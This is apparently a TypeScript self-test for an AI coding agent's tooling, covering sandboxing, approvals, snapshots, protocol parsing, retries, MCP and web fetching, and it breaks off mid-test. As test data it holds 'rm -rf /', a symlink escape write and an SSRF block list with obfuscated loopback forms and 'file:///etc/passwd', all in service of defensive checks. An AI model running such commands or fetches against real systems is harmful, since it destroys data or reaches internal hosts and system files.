import fs from 'node:fs';
import http from 'node:http';
import { fileURLToPath } from 'node:url';
import { execFileSync } from 'node:child_process';
import path from 'node:path';
import os from 'node:os';
import { configWarning, loadConfig } from '../config/config.ts';
import type { Config, Message } from '../types.ts';
import { createSession, loadSession, makeMessage, saveSession } from '../session/session.ts';
import { batchToolCalls, isTruncated, runTurn, type AgentContext } from '../agent/loop.ts';
import { ApprovalPolicy, parseRule, ruleFor } from '../agent/approval.ts';
import { SnapshotStore, shouldSnapshot } from '../agent/snapshot.ts';
import { SubagentPool } from '../agent/subagent.ts';
import { RepeatGuard, fingerprint } from '../agent/repeat.ts';
import { streamChat } from '../llm/index.ts';
import { isRetryable, parseRetryAfter, withRetry } from '../llm/retry.ts';
import { TOOL_DEFINITIONS, lockKeysFor } from '../tools/index.ts';
import { GLOBAL_LOCK, withPathLocks } from '../tools/locks.ts';
import { runCommand } from '../tools/shell.ts';
import { buildSystemPrompt } from '../prompt.ts';
import { McpRegistry } from '../tools/mcp/registry.ts';
import dns from 'node:dns/promises';
import { dnsRejection, htmlToText, isBlockedHost, webFetchTool } from '../tools/web.ts';
import { renderMarkdown } from '../tui/markdown.ts';
import { highlight } from '../tui/highlight.ts';
import { frameDiff } from '../tui/screen.ts';
import { checkBudget, contextBudget, estimateTokens } from '../agent/tokens.ts';
import { compactSession } from '../agent/compact.ts';
import { executeTool } from '../tools/index.ts';
import { BUILTIN_COMMANDS, allCommands, loadCustomCommands, renderPrompt } from '../tui/commands.ts';
import { resolveWithin } from '../util/paths.ts';
import { fitStyled, stringWidth, stripAnsi, wrapSegments, wrapText } from '../util/text.ts';
import { detectSandbox, planSandbox, sandboxSelfCheck, seatbeltProfile } from '../util/sandbox.ts';
import { parseArgs } from './args.ts';
import { analyzeCommand, gitCommandReadOnly, readOnlyCommand } from '../util/shellparse.ts';
import { fireHooks, loadHooks, pendingProjectHooks, projectHooksTrusted, trustProjectHooks } from '../config/hooks.ts';
import { parseBing, parseDuckDuckGo } from '../tools/search_web.ts';
import { diagnosticsTool } from '../tools/lsp.ts';
import { loadSkills, parseFrontmatter, skillIndexText, useSkillTool } from '../tools/skills.ts';

interface Check {
  name: string;
  ok: boolean;
  detail: string;
}

export async function selftest(): Promise<void> {
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'forge-selftest-'));
  const checks: Check[] = [];
  const check = (name: string, ok: boolean, detail = ''): void => { checks.push({ name, ok, detail }); };
  // 局部隔离：高风险段（依赖 git / 网络模拟 / 子进程）单独兜异常，
  // 一段失败只记一条，不让后续所有检查被静默跳过
  const section = async (name: string, fn: () => Promise<void>): Promise<void> => {
    try {
      await fn();
    } catch (err) {
      check(`自检段「${name}」无异常`, false, err instanceof Error ? err.stack ?? err.message : String(err));
    }
  };
  try {
    check('CJK 显示宽度', stringWidth('中文abc') === 7, `stringWidth('中文abc')=${stringWidth('中文abc')}`);
    check('按宽度折行', wrapText('中文abc', 4).length === 2, JSON.stringify(wrapText('中文abc', 4)));
    let blocked = false;
    try { resolveWithin(tmp, '../escape'); } catch { blocked = true; }
    check('路径沙箱阻止越界', blocked);
    {
      // 符号链接/junction 指向工作目录外时，读写都必须被拒绝
      const linkRoot = path.join(tmp, 'linktest');
      const outsideDir = path.join(linkRoot, 'outside');
      const workDir = path.join(linkRoot, 'work');
      fs.mkdirSync(outsideDir, { recursive: true });
      fs.mkdirSync(workDir, { recursive: true });
      fs.writeFileSync(path.join(outsideDir, 'secret.txt'), 'OUTSIDE-SECRET');
      const linkCfg = { ...loadConfig({ provider: 'mock', dataDir: path.join(tmp, 'home'), cwd: workDir, yes: true }) };
      let linked = true;
      try {
        // Windows 用 junction（无需管理员）；POSIX 用目录符号链接
        fs.symlinkSync(outsideDir, path.join(workDir, 'esc'), process.platform === 'win32' ? 'junction' : 'dir');
      } catch {
        linked = false;
      }
      if (linked) {
        const readEsc = await executeTool('read_file', { path: 'esc/secret.txt' }, linkCfg);
        const writeEsc = await executeTool('write_file', { path: 'esc/pwned.txt', content: 'PWNED' }, linkCfg);
        check('路径沙箱：符号链接读取外部文件被拒绝',
          !readEsc.ok && readEsc.output.includes('符号链接'), readEsc.output.slice(0, 80));
        check('路径沙箱：符号链接写入外部文件被拒绝',
          !writeEsc.ok && !fs.existsSync(path.join(outsideDir, 'pwned.txt')), writeEsc.output.slice(0, 80));
        fs.writeFileSync(path.join(workDir, 'normal.txt'), 'NORMAL');
        const normalRead = await executeTool('read_file', { path: 'normal.txt' }, linkCfg);
        const newWrite = await executeTool('write_file', { path: 'sub/dir/new.txt', content: 'NEW' }, linkCfg);
        check('路径沙箱：正常读取与新建深层文件不受影响',
          normalRead.ok && newWrite.ok && fs.existsSync(path.join(workDir, 'sub', 'dir', 'new.txt')));
        let innerLinked = true;
        try {
          fs.symlinkSync(path.join(workDir, 'normal.txt'), path.join(workDir, 'inner'), 'file');
        } catch {
          innerLinked = false; // Windows 文件符号链接可能需要权限
        }
        if (innerLinked) {
          const innerRead = await executeTool('read_file', { path: 'inner' }, linkCfg);
          check('路径沙箱：指向内部的符号链接仍可用', innerRead.ok && innerRead.output.includes('NORMAL'), innerRead.output.slice(0, 80));
        }
      }
    }

    fs.writeFileSync(path.join(tmp, 'package.json'), '{"name":"demo"}\n');
    const cfg = loadConfig({ provider: 'mock', dataDir: path.join(tmp, 'home'), cwd: tmp, yes: true });

    fs.mkdirSync(path.join(tmp, 'home', 'commands'), { recursive: true });
    fs.writeFileSync(path.join(tmp, 'home', 'commands', 'review.md'), '> 全局审查\n全局模板 $ARGUMENTS\n');
    fs.mkdirSync(path.join(tmp, '.forge', 'commands'), { recursive: true });
    fs.writeFileSync(path.join(tmp, '.forge', 'commands', 'review.md'), '> 项目审查\n项目模板 $ARGUMENTS\n');
    fs.writeFileSync(path.join(tmp, '.forge', 'commands', 'notes.md'), '> 记录\n记录：$ARGUMENTS\n');
    const customs = loadCustomCommands(cfg);
    const review = customs.find((c) => c.name === 'review');
    check('自定义 / 命令加载与项目级覆盖', customs.length === 2 && review?.source === 'project' && review?.description === '项目审查', JSON.stringify(customs.map((c) => `${c.name}:${c.description}`)));
    const rendered = renderPrompt(review?.prompt ?? '', 'src/agent.ts');
    check('自定义命令参数替换', rendered.includes('src/agent.ts') && !rendered.includes('$ARGUMENTS'), rendered);
    const all = allCommands(cfg);
    check('命令注册表合并', all.length === BUILTIN_COMMANDS.length + 2, `共 ${all.length} 个`);
    check('内置命令数量', BUILTIN_COMMANDS.length >= 15, `${BUILTIN_COMMANDS.length} 个`);

    const gitRule = ruleFor('bash', { command: 'git status --short' });
    check('授权规则：bash 取首词+子命令', gitRule?.label === 'bash:git status*', gitRule?.label ?? 'null');
    const lsRule = ruleFor('bash', { command: 'ls   -la' });
    check('授权规则：选项退化为首词', lsRule?.label === 'bash:ls*', lsRule?.label ?? 'null');
    const writeRule = ruleFor('write_file', { path: 'src/agent/loop.ts' });
    check('授权规则：写类按目录', writeRule?.label === 'write:src/agent/**', writeRule?.label ?? 'null');
    const policy = new ApprovalPolicy('writes');
    check('授权：未记住时需询问', policy.needs('bash', { command: 'git status' }, false));
    if (gitRule) policy.remember(gitRule);
    check('授权：记住后同类命令放行', !policy.needs('bash', { command: 'git status -s' }, false));
    check('授权：对 bash 按 a 不放行写文件', policy.needs('write_file', { path: 'src/a.ts' }, false));
    check('授权：对 bash 按 a 不放行其它命令', policy.needs('bash', { command: 'rm -rf build' }, false));
    check('授权：只读工具从不询问', !policy.needs('read_file', { path: 'a.ts' }, true));
    check('授权：never 模式全放行', !new ApprovalPolicy('never').needs('bash', { command: 'rm -rf /' }, false));
    check('授权：/deny 能撤销规则', !!gitRule && policy.forget(gitRule.label) && policy.needs('bash', { command: 'git status' }, false));
    const manual = parseRule('write:src/**');
    check('授权：/allow 解析工具前缀', manual?.tool === 'write' && manual?.pattern === 'src/**', JSON.stringify(manual));

    check('快照：只读命令不建快照', !shouldSnapshot('bash', { command: 'ls -la' }) && !shouldSnapshot('bash', { command: 'git status' }));
    check('快照：写类工具与非只读命令建快照', shouldSnapshot('write_file', { path: 'a.txt' }) && shouldSnapshot('bash', { command: 'rm -rf build' }) && shouldSnapshot('bash', { command: 'git commit -m x' }));

    await section('git 快照', async () => {
    const repo = path.join(tmp, 'repo');
    fs.mkdirSync(repo, { recursive: true });
    fs.writeFileSync(path.join(repo, 'a.txt'), 'a\n');
    fs.writeFileSync(path.join(repo, 'b.txt'), 'b\n');
    const gitIn = (args: string[]): string =>
      execFileSync('git', args, {
        cwd: repo,
        encoding: 'utf8',
        stdio: ['ignore', 'pipe', 'ignore'],
        // 与快照同一套固定配置：断言基于 LF 字节，不受用户全局 autocrlf 影响
        env: {
          ...process.env,
          GIT_CONFIG_COUNT: '3',
          GIT_CONFIG_KEY_0: 'core.autocrlf', GIT_CONFIG_VALUE_0: 'false',
          GIT_CONFIG_KEY_1: 'core.safecrlf', GIT_CONFIG_VALUE_1: 'false',
          GIT_CONFIG_KEY_2: 'core.filemode', GIT_CONFIG_VALUE_2: 'false',
        },
      });
    gitIn(['init', '-q', '.']);
    gitIn(['add', '-A']);
    gitIn(['-c', 'user.email=t@t', '-c', 'user.name=t', 'commit', '-qm', 'init']);

    const store = new SnapshotStore(repo, path.join(tmp, 'home-snap'), 'sess-git');
    const snap = store.create('write_file a.txt');
    fs.writeFileSync(path.join(repo, 'a.txt'), 'BROKEN\n');
    fs.rmSync(path.join(repo, 'b.txt'));
    fs.writeFileSync(path.join(repo, 'c.txt'), 'new\n');
    const undoMsg = store.restore();
    check('快照：git 仓库恢复被改与被删的文件',
      fs.readFileSync(path.join(repo, 'a.txt'), 'utf8') === 'a\n' && fs.existsSync(path.join(repo, 'b.txt')), undoMsg);
    check('快照：清掉快照之后新增的文件', !fs.existsSync(path.join(repo, 'c.txt')), undoMsg);
    check('快照：git log 不被污染', gitIn(['log', '--oneline']).trim().split('\n').length === 1);
    check('快照：影子 ref 存在于 refs/forge', gitIn(['for-each-ref', 'refs/forge']).includes(`refs/forge/checkpoints/${snap?.id}`));
    check('快照：恢复后工作区与索引一致', gitIn(['status', '--porcelain']).trim() === '');
    check('快照：列表能读出编号与标签', store.list().some((e) => e.id === snap?.id && e.label.includes('a.txt')));
    });

    await section('非 git 快照', async () => {
    const plain = path.join(tmp, 'plain');
    fs.mkdirSync(plain, { recursive: true });
    fs.writeFileSync(path.join(plain, 'x.txt'), 'x\n');
    fs.writeFileSync(path.join(plain, 'y.txt'), 'y\n');
    const store2 = new SnapshotStore(plain, path.join(tmp, 'home-snap'), 'sess-copy');
    store2.create('write_file x.txt');
    fs.writeFileSync(path.join(plain, 'x.txt'), 'BROKEN\n');
    fs.rmSync(path.join(plain, 'y.txt'));
    fs.writeFileSync(path.join(plain, 'z.txt'), 'new\n');
    const copyMsg = store2.restore();
    check('快照：非 git 目录降级为文件拷贝',
      fs.readFileSync(path.join(plain, 'x.txt'), 'utf8') === 'x\n'
      && fs.existsSync(path.join(plain, 'y.txt'))
      && !fs.existsSync(path.join(plain, 'z.txt')), copyMsg);
    });

    // ---- 协议适配：本地 SSE 服务器模拟三家形状 ----
    interface Served { url: string; close: () => Promise<void>; body: () => string }
    const serveSse = async (chunks: string[]): Promise<Served> => {
      let captured = '';
      const server = http.createServer((req, res) => {
        let body = '';
        req.on('data', (b: Buffer) => { body += b.toString(); });
        req.on('end', () => {
          captured = body;
          res.writeHead(200, { 'content-type': 'text/event-stream' });
          for (const chunk of chunks) res.write(`data: ${chunk}\n\n`);
          res.end();
        });
      });
      await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
      const port = (server.address() as { port: number }).port;
      return {
        url: `http://127.0.0.1:${port}`,
        close: () => new Promise<void>((resolve) => server.close(() => resolve())),
        body: () => captured,
      };
    };
    const collect = async (cfg: Config): Promise<{ text: string; calls: Array<{ name: string; args: Record<string, unknown> }>; usage: { input: number; output: number } | null }> => {
      let text = '';
      const calls: Array<{ name: string; args: Record<string, unknown> }> = [];
      let usage: { input: number; output: number } | null = null;
      for await (const ev of streamChat({
        cfg,
        systemPrompt: 'sys',
        messages: [makeMessage('user', 'hi')],
        tools: TOOL_DEFINITIONS,
      })) {
        if (ev.type === 'text') text += ev.delta;
        else if (ev.type === 'tool_call') calls.push({ name: ev.call.name, args: ev.call.args });
        else if (ev.type === 'usage') usage = ev.usage;
      }
      return { text, calls, usage };
    };
    const protocolCfg = (provider: string, baseURL: string): Config =>
      loadConfig({ provider, baseURL, apiKey: 'test-key', dataDir: path.join(tmp, 'home-proto'), cwd: tmp });

    const openaiSrv = await serveSse([
      JSON.stringify({ choices: [{ delta: { content: '你好' } }] }),
      JSON.stringify({ choices: [{ delta: { tool_calls: [{ index: 0, id: 'c1', function: { name: 'read_file', arguments: '{"path":' } }] } }] }),
      JSON.stringify({ choices: [{ delta: { tool_calls: [{ index: 0, function: { arguments: '"a.txt"}' } }] } }] }),
      JSON.stringify({ choices: [{ finish_reason: 'tool_calls' }], usage: { prompt_tokens: 7, completion_tokens: 3 } }),
      '[DONE]',
    ]);
    const openaiOut = await collect(protocolCfg('openai', openaiSrv.url));
    await openaiSrv.close();
    check('协议：OpenAI 兼容流式拼装',
      openaiOut.text === '你好' && openaiOut.calls[0]?.name === 'read_file'
      && openaiOut.calls[0]?.args.path === 'a.txt' && openaiOut.usage?.input === 7, JSON.stringify(openaiOut));

    const anthropicSrv = await serveSse([
      JSON.stringify({ type: 'message_start', message: { usage: { input_tokens: 11, output_tokens: 0 } } }),
      JSON.stringify({ type: 'content_block_start', content_block: { type: 'text' } }),
      JSON.stringify({ type: 'content_block_delta', delta: { type: 'text_delta', text: '看' } }),
      JSON.stringify({ type: 'content_block_stop' }),
      JSON.stringify({ type: 'content_block_start', content_block: { type: 'tool_use', id: 'tu_1', name: 'read_file' } }),
      JSON.stringify({ type: 'content_block_delta', delta: { type: 'input_json_delta', partial_json: '{"path":"a.txt"}' } }),
      JSON.stringify({ type: 'content_block_stop' }),
      JSON.stringify({ type: 'message_delta', delta: { stop_reason: 'tool_use' }, usage: { output_tokens: 5 } }),
    ]);
    const anthropicOut = await collect(protocolCfg('anthropic', anthropicSrv.url));
    const anthropicBody = anthropicSrv.body();
    await anthropicSrv.close();
    check('协议：Anthropic 流式拼装',
      anthropicOut.text === '看' && anthropicOut.calls[0]?.name === 'read_file'
      && anthropicOut.calls[0]?.args.path === 'a.txt' && anthropicOut.usage?.input === 11, JSON.stringify(anthropicOut));
    check('协议：Anthropic 请求带 cache_control 与 input_schema',
      anthropicBody.includes('"cache_control":{"type":"ephemeral"}') && anthropicBody.includes('"input_schema"'), anthropicBody.slice(0, 200));

    const geminiSrv = await serveSse([
      JSON.stringify({ candidates: [{ content: { parts: [{ text: '看' }] } }] }),
      JSON.stringify({ candidates: [{ content: { parts: [{ functionCall: { name: 'read_file', args: { path: 'a.txt' } } }] }, finishReason: 'STOP' }] }),
      JSON.stringify({ usageMetadata: { promptTokenCount: 9, candidatesTokenCount: 4 } }),
    ]);
    const geminiOut = await collect(protocolCfg('gemini', geminiSrv.url));
    await geminiSrv.close();
    check('协议：Gemini 流式拼装',
      geminiOut.text === '看' && geminiOut.calls[0]?.name === 'read_file'
      && geminiOut.calls[0]?.args.path === 'a.txt' && geminiOut.usage?.input === 9, JSON.stringify(geminiOut));

    // ---- 重试 ----
    const retryDelays: number[] = [];
    let retryCalls = 0;
    const flaky = await withRetry(async () => {
      retryCalls++;
      if (retryCalls < 3) throw Object.assign(new Error('429'), { status: 429 });
      return 'ok';
    }, { sleepFn: async (ms) => { retryDelays.push(ms); }, baseDelayMs: 500 });
    check('重试：429 退避后成功', flaky === 'ok' && retryCalls === 3, `${retryCalls} 次`);
    check('重试：退避按指数增长', retryDelays.length === 2 && retryDelays[0] >= 500 && retryDelays[1] >= 1000, JSON.stringify(retryDelays));

    let authCalls = 0;
    let authStatus: number | undefined;
    try {
      await withRetry(async () => {
        authCalls++;
        throw Object.assign(new Error('401'), { status: 401 });
      }, { sleepFn: async () => {} });
    } catch (err) {
      authStatus = (err as { status?: number }).status;
    }
    check('重试：401 不重试', authCalls === 1 && authStatus === 401, `${authCalls} 次`);

    const afterDelays: number[] = [];
    await withRetry(async () => {
      throw Object.assign(new Error('429'), { status: 429, retryAfterMs: 3000 });
    }, { attempts: 2, sleepFn: async (ms) => { afterDelays.push(ms); }, baseDelayMs: 1 }).catch(() => {});
    check('重试：遵守 Retry-After', afterDelays[0] >= 3000, JSON.stringify(afterDelays));
    check('重试：Retry-After 支持秒数与 HTTP 日期',
      parseRetryAfter('2') === 2000 && (parseRetryAfter(new Date(Date.now() + 5000).toUTCString()) ?? 0) > 3000);
    check('重试：5xx 可重试、4xx 不可', isRetryable({ status: 503 }) && !isRetryable({ status: 404 }) && !isRetryable({ status: 422 }));

    let flakyHits = 0;
    const flakyServer = http.createServer((req, res) => {
      req.resume();
      req.on('end', () => {
        flakyHits++;
        if (flakyHits === 1) {
          res.writeHead(429, { 'retry-after': '0' });
          res.end('rate limited');
          return;
        }
        res.writeHead(200, { 'content-type': 'text/event-stream' });
        res.write(`data: ${JSON.stringify({ choices: [{ delta: { content: 'ok' } }] })}\n\n`);
        res.write('data: [DONE]\n\n');
        res.end();
      });
    });
    await new Promise<void>((resolve) => flakyServer.listen(0, '127.0.0.1', resolve));
    const flakyPort = (flakyServer.address() as { port: number }).port;
    let retryNotices = 0;
    let flakyText = '';
    for await (const ev of streamChat({
      cfg: loadConfig({ provider: 'openai', baseURL: `http://127.0.0.1:${flakyPort}`, apiKey: 'k', dataDir: path.join(tmp, 'home-retry'), cwd: tmp }),
      systemPrompt: 's',
      messages: [makeMessage('user', 'hi')],
      tools: [],
      onRetry: () => { retryNotices++; },
    })) {
      if (ev.type === 'text') flakyText += ev.delta;
    }
    await new Promise<void>((resolve) => flakyServer.close(() => resolve()));
    check('重试：真实请求 429 后自动恢复', flakyText === 'ok' && flakyHits === 2 && retryNotices === 1, `hits=${flakyHits} notices=${retryNotices}`);

    const glob = await executeTool('glob', { pattern: '**/*.json' }, cfg);
    check('glob 查找文件', glob.ok && glob.output.includes('package.json'), glob.output.slice(0, 120));
    const grep = await executeTool('grep', { pattern: 'demo', glob: '*.json' }, cfg);
    check('grep 搜索内容', grep.ok && grep.output.includes('package.json'), grep.output.slice(0, 120));
    const read = await executeTool('read_file', { path: 'package.json' }, cfg);
    check('read_file 输出行号', read.ok && read.output.includes('1 |'), read.output.slice(0, 120));
    const edit = await executeTool('edit_file', { path: 'package.json', old_str: 'demo', new_str: 'demo2' }, cfg);
    check('edit_file 精确替换', edit.ok && fs.readFileSync(path.join(tmp, 'package.json'), 'utf8').includes('demo2'), edit.output);
    const noMatch = await executeTool('edit_file', { path: 'package.json', old_str: 'missing', new_str: 'x' }, cfg);
    check('edit_file 拒绝不存在的原文', !noMatch.ok, noMatch.output);

    fs.writeFileSync(path.join(tmp, 'fuzzy.txt'), 'function f() {\n    return 1;\n}\n');
    const fuzzyEdit = await executeTool('edit_file', {
      path: 'fuzzy.txt',
      old_str: 'function f() {\n  return 1;\n}',
      new_str: 'function f() {\n  return 2;\n}',
    }, cfg);
    check('编辑：缩进差异走模糊匹配',
      fuzzyEdit.ok && fs.readFileSync(path.join(tmp, 'fuzzy.txt'), 'utf8') === 'function f() {\n  return 2;\n}\n' && fuzzyEdit.output.includes('模糊匹配'),
      fuzzyEdit.output);

    fs.writeFileSync(path.join(tmp, 'dup.txt'), 'a\nfoo\nb\nfoo\nc\n');
    const dup = await executeTool('edit_file', { path: 'dup.txt', old_str: 'foo', new_str: 'bar' }, cfg);
    check('编辑：多重匹配返回行号与上下文', !dup.ok && dup.output.includes('第 2 行') && dup.output.includes('第 4 行'), dup.output);

    fs.writeFileSync(path.join(tmp, 'dollar.txt'), 'price: 10\n');
    const dollar = await executeTool('edit_file', { path: 'dollar.txt', old_str: '10', new_str: '$&$1' }, cfg);
    check('编辑：new_str 里的 $ 不被当成替换模式',
      dollar.ok && fs.readFileSync(path.join(tmp, 'dollar.txt'), 'utf8') === 'price: $&$1\n',
      fs.readFileSync(path.join(tmp, 'dollar.txt'), 'utf8'));

    fs.writeFileSync(path.join(tmp, 'p.txt'), 'one\ntwo\nthree\nfour\nfive\n');
    const multiHunk = '--- a/p.txt\n+++ b/p.txt\n@@ -1,2 +1,2 @@\n one\n-two\n+TWO\n@@ -4,2 +4,2 @@\n four\n-five\n+FIVE\n';
    const patched = await executeTool('apply_patch', { patch: multiHunk }, cfg);
    check('编辑：apply_patch 多 hunk',
      patched.ok && fs.readFileSync(path.join(tmp, 'p.txt'), 'utf8') === 'one\nTWO\nthree\nfour\nFIVE\n', patched.output);

    const beforeBad = fs.readFileSync(path.join(tmp, 'p.txt'), 'utf8');
    const badPatch = '--- a/p.txt\n+++ b/p.txt\n@@ -1,1 +1,1 @@\n one\n+ONE\n@@ -9,1 +9,1 @@\n nonexistent\n+X\n';
    const badResult = await executeTool('apply_patch', { patch: badPatch }, cfg);
    check('编辑：apply_patch 任一 hunk 失败则整体不写入',
      !badResult.ok && fs.readFileSync(path.join(tmp, 'p.txt'), 'utf8') === beforeBad, badResult.output);

    const filePatch = '*** Add File: new/dir/n.txt\n+hello\n*** Delete File: dup.txt\n';
    const fileResult = await executeTool('apply_patch', { patch: filePatch }, cfg);
    check('编辑：apply_patch 支持新增与删除文件',
      fileResult.ok && fs.readFileSync(path.join(tmp, 'new/dir/n.txt'), 'utf8').trim() === 'hello' && !fs.existsSync(path.join(tmp, 'dup.txt')),
      fileResult.output);

    // ---- 并行与写锁 ----
    const mk = (name: string): { id: string; name: string; args: Record<string, unknown> } => ({ id: name, name, args: {} });
    const batched = batchToolCalls([mk('read_file'), mk('grep'), mk('write_file'), mk('read_file'), mk('glob')]);
    check('并行：连续只读合批、写类为屏障',
      batched.length === 3 && batched[0].length === 2 && batched[1].length === 1 && batched[2].length === 2,
      batched.map((b) => b.map((c) => c.name).join('+')).join(' | '));

    check('写锁：只读工具不占锁、bash 占全局锁',
      lockKeysFor('read_file', { path: 'a.txt' }, cfg).length === 0
      && lockKeysFor('bash', { command: 'ls' }, cfg)[0] === GLOBAL_LOCK
      && lockKeysFor('write_file', { path: 'a.txt' }, cfg)[0].endsWith('a.txt'),
      JSON.stringify(lockKeysFor('write_file', { path: 'a.txt' }, cfg)));

    let sameConcurrent = 0;
    let sameMax = 0;
    const sameKey = path.join(tmp, 'locked.txt');
    await Promise.all([1, 2, 3].map(() => withPathLocks([sameKey], async () => {
      sameConcurrent++;
      sameMax = Math.max(sameMax, sameConcurrent);
      await new Promise((resolve) => setTimeout(resolve, 15));
      sameConcurrent--;
    })));
    check('写锁：同一路径串行执行', sameMax === 1, `峰值并发 ${sameMax}`);

    let otherConcurrent = 0;
    let otherMax = 0;
    await Promise.all([1, 2].map((i) => withPathLocks([path.join(tmp, `free-${i}.txt`)], async () => {
      otherConcurrent++;
      otherMax = Math.max(otherMax, otherConcurrent);
      await new Promise((resolve) => setTimeout(resolve, 15));
      otherConcurrent--;
    })));
    check('写锁：不同路径互不阻塞', otherMax === 2, `峰值并发 ${otherMax}`);

    let lockErrors = 0;
    await withPathLocks([sameKey], async () => { throw new Error('boom'); }).catch(() => { lockErrors++; });
    const afterFailure = await withPathLocks([sameKey], async () => 'ok');
    check('写锁：前一个任务失败不会卡死后续', lockErrors === 1 && afterFailure === 'ok');

    // ---- 子 agent ----
    const parentSession = createSession(tmp);
    const poolSeen: string[] = [];
    const pool = new SubagentPool({
      cfg,
      approval: new ApprovalPolicy('writes'),
      emit: (event) => {
        if (event.type === 'subagent') poolSeen.push(`${event.activity.index}:${event.activity.status}:${event.activity.toolCount}`);
      },
      confirm: async (request, label) => {
        poolSeen.push(`${label}:${request.name}`);
        return 'yes';
      },
    });
    const subResult = await pool.spawn('请写入一个子 agent 文件');
    check('子 agent：返回子会话的最终答复', subResult.ok && subResult.output.includes('演示回复'), subResult.output.slice(0, 80));
    check('子 agent：父会话不被子 agent 写入', parentSession.messages.length === 0);
    check('子 agent：授权冒泡到主会话并标明来源',
      poolSeen.some((entry) => entry.startsWith('子 agent #1:write_file')), poolSeen.join(' | '));
    check('子 agent：活动事件带工具计数', poolSeen.some((entry) => entry === '1:done:1'), poolSeen.join(' | '));

    const order: string[] = [];
    const lastStatus = new Map<number, string>();
    const serialPool = new SubagentPool({
      cfg,
      approval: new ApprovalPolicy('never'),
      emit: (event) => {
        if (event.type !== 'subagent') return;
        const { index, status } = event.activity;
        // 每次子 agent 有动静都会重发事件，这里只记录状态跃迁
        if (lastStatus.get(index) === status) return;
        lastStatus.set(index, status);
        order.push(`${status === 'running' ? 'start' : status === 'done' ? 'end' : 'error'}${index}`);
      },
      confirm: async () => 'yes',
    }, 1);
    await Promise.all([serialPool.spawn('读取文件 package.json'), serialPool.spawn('读取文件 package.json')]);
    check('子 agent：并发上限生效（limit=1 时严格串行）',
      order.join(',') === 'start1,end1,start2,end2', order.join(','));

    const depthPool = new SubagentPool({
      cfg,
      approval: new ApprovalPolicy('never'),
      emit: () => {},
      confirm: async () => 'yes',
    });
    await depthPool.spawn('用子 agent 并行看一下项目');
    check('子 agent：深度固定为 1，子 agent 不能再派子 agent', depthPool.spawned === 1);

    // ---- MCP ----
    const fixture = [
      "import fs from 'node:fs';",
      "let buf = '';",
      "const argv = process.argv.slice(2);",
      "const failFlag = argv.indexOf('--fail-first');",
      "const marker = failFlag >= 0 ? argv[failFlag + 1] : null;",
      "let calls = 0;",
      "const send = (obj) => process.stdout.write(JSON.stringify(obj) + '\\n');",
      "function handle(line) {",
      "  let msg;",
      "  try { msg = JSON.parse(line); } catch { return; }",
      "  if (msg.method === 'initialize') {",
      "    send({ jsonrpc: '2.0', id: msg.id, result: { protocolVersion: '2024-11-05', capabilities: { tools: {} }, serverInfo: { name: 'echo', version: '1.0.0' } } });",
      "  } else if (msg.method === 'notifications/initialized') {",
      "    return;",
      "  } else if (msg.method === 'tools/list') {",
      "    send({ jsonrpc: '2.0', id: msg.id, result: { tools: [ { name: 'echo', description: '回显文本', inputSchema: { type: 'object', properties: { text: { type: 'string' } }, required: ['text'] } } ] } });",
      "  } else if (msg.method === 'tools/call') {",
      "    calls++;",
      "    if (marker && !fs.existsSync(marker)) { fs.writeFileSync(marker, '1'); process.exit(1); }",
      "    send({ jsonrpc: '2.0', id: msg.id, result: { content: [ { type: 'text', text: 'echo: ' + (msg.params.arguments?.text ?? '') } ] } });",
      "  } else if (msg.id !== undefined) {",
      "    send({ jsonrpc: '2.0', id: msg.id, error: { code: -32601, message: 'unknown method ' + msg.method } });",
      "  }",
      "}",
      "process.stdin.on('data', (chunk) => {",
      "  buf += chunk.toString();",
      "  let nl = buf.indexOf('\\n');",
      "  while (nl >= 0) {",
      "    const line = buf.slice(0, nl).trim();",
      "    buf = buf.slice(nl + 1);",
      "    nl = buf.indexOf('\\n');",
      "    if (line) handle(line);",
      "  }",
      "});",
    ].join('\n');
    const mcpDir = path.join(tmp, 'mcp');
    fs.mkdirSync(mcpDir, { recursive: true });
    const serverPath = path.join(mcpDir, 'echo-server.mjs');
    fs.writeFileSync(serverPath, fixture);
    const mcpFile = path.join(tmp, '.forge', 'mcp.json');
    fs.writeFileSync(mcpFile, JSON.stringify({ servers: { echo: { command: 'node', args: [serverPath] } } }));

    const registry = await McpRegistry.create(cfg, () => {});
    const mcpDefs = registry.toolDefinitions();
    check('MCP：握手并列出外部工具',
      registry.count === 1 && mcpDefs.some((t) => t.name === 'mcp__echo__echo'), JSON.stringify(mcpDefs.map((t) => t.name)));
    check('MCP：外部工具默认需要授权', mcpDefs.every((t) => t.readOnly === false));
    const mcpCall = await registry.call('mcp__echo__echo', { text: 'hi' });
    check('MCP：调用外部工具并取回文本', mcpCall.ok && mcpCall.output.includes('echo: hi'), mcpCall.output);
    check('MCP：未知工具名有明确报错', !(await registry.call('mcp__echo__nope', {})).ok);
    await registry.close();

    fs.writeFileSync(mcpFile, JSON.stringify({
      servers: { echo: { command: 'node', args: [serverPath, '--fail-first', path.join(mcpDir, 'crashed')] } },
    }));
    const flakyRegistry = await McpRegistry.create(cfg, () => {});
    const revived = await flakyRegistry.call('mcp__echo__echo', { text: 'after' });
    check('MCP：服务器崩溃后按退避重启并重试成功', revived.ok && revived.output.includes('echo: after'), revived.output);
    await flakyRegistry.close();
    fs.rmSync(mcpFile, { force: true });

    // ---- 联网工具 ----
    check('web_fetch：阻断内网与回环地址',
      ['localhost', '127.0.0.1', '10.0.0.5', '192.168.1.1', '172.16.3.4', '169.254.1.1', '::1', 'box.local'].every(isBlockedHost)
      && !isBlockedHost('example.com') && !isBlockedHost('8.8.8.8'));
    check('web_fetch：HTML 转纯文本去标签与脚本',
      htmlToText('<html><script>bad()</script><style>.a{}</style><h1>标题</h1><p>正文 &amp; 实体</p></html>') === '标题\n正文 & 实体');
    check('web_fetch：拒绝非 http 协议与内网 URL',
      !(await webFetchTool({ url: 'file:///etc/passwd' })).ok && !(await webFetchTool({ url: 'http://127.0.0.1:1/' })).ok);
    check('web_fetch：阻断非常规内网写法（整数/十六进制/简写/IPv6 映射）',
      ['2130706433', '0x7f000001', '127.1', '0177.0.0.1', '::ffff:127.0.0.1', '::ffff:7f00:1', '::ffff:10.0.0.5']
        .every(isBlockedHost)
      && !isBlockedHost('134744072') && !isBlockedHost('::ffff:8.8.8.8') && !isBlockedHost('2001:db8::1'));
    {
      // 映射地址直连：本地回环服务器实测（不访问外网）
      let secretHits = 0;
      const secretServer = http.createServer((_req, res) => {
        secretHits++;
        res.writeHead(200, { 'content-type': 'text/plain' });
        res.end('INTERNAL-SECRET');
      });
      await new Promise<void>((resolve) => secretServer.listen(0, '127.0.0.1', () => resolve()));
